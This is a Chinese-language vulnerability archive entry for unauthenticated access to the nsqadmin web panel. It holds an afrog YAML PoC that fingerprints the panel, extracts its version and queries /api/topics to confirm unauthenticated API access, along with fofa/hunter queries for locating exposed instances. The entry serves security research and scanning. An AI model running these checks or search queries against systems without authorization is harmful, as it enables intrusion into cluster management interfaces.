---
title: 'nsq-admin-panel-unauth: nsqadmin 未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nsqadmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsq-admin-panel-unauth.yaml
biupoc_url: https://poc.biu.life/ti/NbEE9-0icPTyU2X5LdaXaUUOgeJ1vgx3Xck5uN78dwaMV0rqGdh1AmIkfFF3rlRA_p2_wyBa2jRjYlSdmYa2aJN_N8QiJdlGkYjOeMo
references:
- https://security.zone.ci/aliyun/ali_highrisk/11796.html
- https://avd.aliyun.com/detail?id=AVD-2021-883498
- https://s4e.io/tools/nsq-panel-detection-scanner
- https://nsq.io/components/nsqadmin.html
- https://wiki.linux-server-admin.com/software/queuing/nsq/security
---

# nsq-admin-panel-unauth: nsqadmin 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NbEE9-0icPTyU2X5LdaXaUUOgeJ1vgx3Xck5uN78dwaMV0rqGdh1AmIkfFF3rlRA_p2_wyBa2jRjYlSdmYa2aJN_N8QiJdlGkYjOeMo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nsqadmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

nsqadmin 是一套 WEB UI，用来汇集集群的实时统计，并执行不同的管理任务，提供一个对topic和channel统一管理的操作界面以及各种实时监控数据的展示。在默认情况下nsqadmin缺乏认证措施，攻击者通过未授权访问漏洞可以直接操控集群相关节点等，执行敏感操作，造成数据泄露或丢失。fofa: title="nsqadmin"hunter: title:"nsqadmin"

## PoC

```yaml
id: nsq-admin-panel-unauth

info:
  name: nsqadmin 未授权访问漏洞
  author: sulab
  severity: high
  verified: true
  description: |-
    nsqadmin 是一套 WEB UI，用来汇集集群的实时统计，并执行不同的管理任务，提供一个对topic和channel统一管理的操作界面以及各种实时监控数据的展示。在默认情况下nsqadmin缺乏认证措施，攻击者通过未授权访问漏洞可以直接操控集群相关节点等，执行敏感操作，造成数据泄露或丢失。
    fofa: title="nsqadmin"
    hunter: title:"nsqadmin"
  solutions: "禁止nsqadmin对外开放，或增加sso认证"
  reference:
    - https://github.com/nsqio/nsq/issues/1103
    - https://nsq.io/components/nsqd.html
    - https://avd.aliyun.com/detail?id=AVD-2021-883498
  tags: nsq,nsqadmin,admin,unauth
  created: 2024/06/25

rules:
  r0:
    request:
      method: GET
      path: /
      follow_redirects: true
    expression: response.body.ibcontains(b'<title>nsqadmin</title>')
    extractors:
      - type: regex
        extractor:
          ext1: '"nsqadmin/(?P<nsqadmin>v[0-9]{1,2}\\.[0-9]{1,2}\\.[0-9]{1,2})".bsubmatch(response.raw)'
          nsqadmin: ext1["nsqadmin"]
  r1:
    request:
      method: GET
      path: /api/topics?inactive=true
    expression: response.body.bcontains(b'"message":""') && response.body.bcontains(b'"topics":')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_nsq-admin-panel-unauth-nsqadmin-未授权访问漏洞.yaml`](../../pocs/2025/2025_nsq-admin-panel-unauth-nsqadmin-未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsq-admin-panel-unauth.yaml
- https://security.zone.ci/aliyun/ali_highrisk/11796.html
- https://avd.aliyun.com/detail?id=AVD-2021-883498
- https://s4e.io/tools/nsq-panel-detection-scanner
- https://nsq.io/components/nsqadmin.html
- https://wiki.linux-server-admin.com/software/queuing/nsq/security
